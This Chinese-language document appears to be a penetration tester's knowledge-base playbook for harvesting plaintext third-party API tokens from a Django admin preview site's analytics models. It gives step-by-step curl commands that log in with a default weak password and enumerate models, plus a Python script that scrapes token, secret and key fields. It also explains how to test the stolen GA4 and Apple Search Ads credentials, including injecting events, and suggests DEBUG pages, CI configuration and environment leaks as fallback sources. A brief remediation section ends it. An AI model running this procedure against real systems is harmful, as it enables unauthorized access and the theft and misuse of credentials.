# Django Admin 明文回显第三方 API Token（analytics 模型，可复现手册）

同一套 Django admin 会话下，django-allauth 的 SocialApp 只是其中一个泄漏点（OAuth secret / Apple ES256 私钥，
见知识库条目 `django-admin-socialapp-plaintext-oauth-credentials`，id=986）。
**自研 analytics / 广告归因类模型**往往把第三方 API Token 当成普通的 CharField 存库并注册进 admin，
change 页 HTML 因此直接带明文——这不是 SocialApp 的专属问题，任何「token 字段 + 默认 admin」的组合都成立。

本条记录的是同一后台（同族分支预览环境）上命中 `analytics` 应用的实测点：
- `analytics.DestinationConfig` → GA4 Measurement Protocol 的 **api_secret**
- `analytics.AsaAttribution` → **Apple Search Ads / attribution token**

## 1. 前置条件
- 已有 Django admin staff/superuser 会话。
  POST `/admin/login/?next=/admin/`（username=admin，password 为默认弱口令，同目标见 kb id=981 / 986）
  返回 `302 Location: /admin/`；GET `/admin/` 200。
- 站点把 analytics 类模型注册进了 `admin.site`（自研 app 很常见，没有权限控制细分）。
- 执行机不要走系统代理：`curl --noproxy '*'`；python `requests.Session().trust_env = False`，
  否则代理的 502/空页会被误判成「模型不存在」。

## 2. 定位模型（不用猜，从 admin 首页走）
```bash
B=https://<PREVIEW_HOST>        # 换目标只改这行
JAR=admin.jar                   # 由上一步登录产生

# 2.1 拿 app / model 清单：/admin/ 首页的 app 列表 + 每个 app 的 changelist
curl -sS --noproxy '*' -b "$JAR" -o index.html "$B/admin/"
grep -oE 'href="/admin/[a-z0-9_]+/"' index.html | sort -u

# 2.2 进入候选 app（关键词：analytics / tracking / marketing / attribution / integration）
curl -sS --noproxy '*' -b "$JAR" -o analytics.html "$B/admin/analytics/"
grep -oE 'href="/admin/analytics/[a-z0-9_]+/"' analytics.html | sort -u
# 实测出现：/admin/analytics/destinationconfig/、/admin/analytics/asaattribution/

# 2.3 changelist 取对象 id
curl -sS --noproxy '*' -b "$JAR" "$B/admin/analytics/destinationconfig/" \
  | grep -oE '/admin/analytics/destinationconfig/[0-9]+/change/' | sort -u
```

## 3. 逐条 change 页取明文（本文档实测的四发）
```bash
# GA4 Measurement Protocol 配置（api_secret / measurement_id 等）
curl -sS --noproxy '*' -b "$JAR" -o dc_1.html \
  -w 'destinationconfig/1 %{http_code} %{size_download}B\n' \
  "$B/admin/analytics/destinationconfig/1/change/"

# Apple Search Ads / attribution token
curl -sS --noproxy '*' -b "$JAR" -o asa_18.html \
  -w 'asaattribution/18 %{http_code} %{size_download}B\n' \
  "$B/admin/analytics/asaattribution/18/change/"

# 同页顺带确认 OAuth 侧（已由 kb 986 覆盖，这里只做交叉确认）
for i in 2 3 4; do
  curl -sS --noproxy '*' -b "$JAR" -o "socialapp_$i.html" \
    -w "socialapp/$i %{http_code} %{size_download}B\n" \
    "$B/admin/socialaccount/socialapp/$i/change/?_changelist_filters=all%3D"
done
```

判据：**200 且 HTML 源码里 token 字段的 value 非空、非掩码**。渲染成 password 框也不算保护，
`value="..."` 属性里仍是明文。

抠值（只打前缀/长度，避免把凭据写进日志）：
```bash
python3 - <<'EOF'
import re, glob, html
TOKENISH = re.compile(r'(token|secret|key|password|credential)', re.I)
for f in sorted(glob.glob('dc_*.html') + glob.glob('asa_*.html')):
    t = open(f, encoding='utf-8', errors='ignore').read()
    print('==', f)
    # input/textarea 的 name
    for m in re.finditer(r'<input[^>]+name="([^"]+)"[^>]*?(?:value="([^"]*)")?', t):
        name, val = m.group(1), m.group(2) or ''
        if TOKENISH.search(name) and val:
            print(f'  {name} = {html.unescape(val)[:80]}  (len={len(html.unescape(val))})')
    # admin 只读字段常以 <div class="readonly"> 文本形式出现
    for m in re.finditer(r'<div class="readonly">([^<]{8,})</div>', t):
        v = html.unescape(m.group(1)).strip()
        print('  readonly =', v[:80], f'(len={len(v)})')
EOF
```

本次实测字段（值已脱敏，仅示意字段名与形态）：

| 模型 / 对象 | 字段 | 形态 |
|---|---|---|
| analytics/destinationconfig/1 | Access token | GA4 Measurement Protocol 的 `api_secret`（短随机串） |
| analytics/asaattribution/18 | Token | Apple Search Ads / 归因用长 token |
| socialaccount/socialapp/2 | Secret key | Discord OAuth client secret（见 kb 986） |
| socialaccount/socialapp/3 | Secret key / Key / Settings | Apple SIWA client secret + Key ID + ES256 PKCS#8 私钥 JSON（见 kb 986） |
| socialaccount/socialapp/4 | Secret key | Facebook app secret（见 kb 986） |

## 4. 凭据用途与有效性判定（别把「读到了」当成「可用」）
- **GA4 Measurement Protocol api_secret**：用于向站方 GA4 属性注入事件。
  端点 `POST https://www.google-analytics.com/mp/collect?measurement_id=<G-XXXX>&api_secret=<token>`，
  需要同配置里的 `measurement_id`（同一 change 页/同模型的其它字段）。
  注意：MP 对无效 secret **通常也回 204 静默丢弃**，只靠 HTTP 码判不出真伪；
  要看 `/debug/mp/collect` 返回的 validationMessages，或在 GA4 实时报表侧观察事件是否落地。
  因此本条只确认「明文可读」，可用性需按上述方式另测。
- **Apple Search Ads / attribution token**：用于以站方身份访问 Apple 广告归因/搜索广告侧接口。
  具体端点与所需配套参数（orgId、clientId 等）取决于部署方式，取材前先从同模型的其它字段确认，
  不要凭一条 token 就宣称已接管 Apple 广告账号。
- 有效性总原则：真实值 + 假 code/假参数 与 随机值 + 同一假参数 做对照，
  错误码落在「参数/授权错误」而非「凭据无效」才说明凭据本身有效。

## 5. 失败 / 踩坑
| 现象 | 原因 | 处置 |
|---|---|---|
| change 页 302 → `/admin/login/?next=...` | 会话过期 / cookie 与 csrftoken 不同 jar | 重新登录，全程同一 cookie jar |
| 404 | 该模型未注册进 admin / app 名不是 analytics | 从 `/admin/` 首页按真实 app 路径走，别猜 |
| 200 但字段为空 | token 由环境变量/配置中心注入，库里没值 | 改从 DEBUG 页、CI 配置、env 泄漏面取 |
| 页面显示 `********` | 只是渲染 | 一定 grep HTML 源码里的 `value="..."` |
| 字段是加密 CharField | 自定义加密存储 | admin 回显可能是解密值或掩码；掩码就放弃该字段 |
| changelist 0 行 | admin 按 current Site/租户过滤 | 加 `?all=` 或换 superuser 账号 |

## 6. 边界
本条证明的是「后台明文回显第三方凭据」，属于凭据泄漏面；
**不等于**已经用这些 token 打到第三方平台或影响资金面。
处置建议：轮换 GA4 api_secret、Apple Search Ads token，并收紧 analytics 模型的 admin 字段权限
（`readonly_fields` 不解决，需 `forms.PasswordInput` 或干脆不注册敏感字段）。
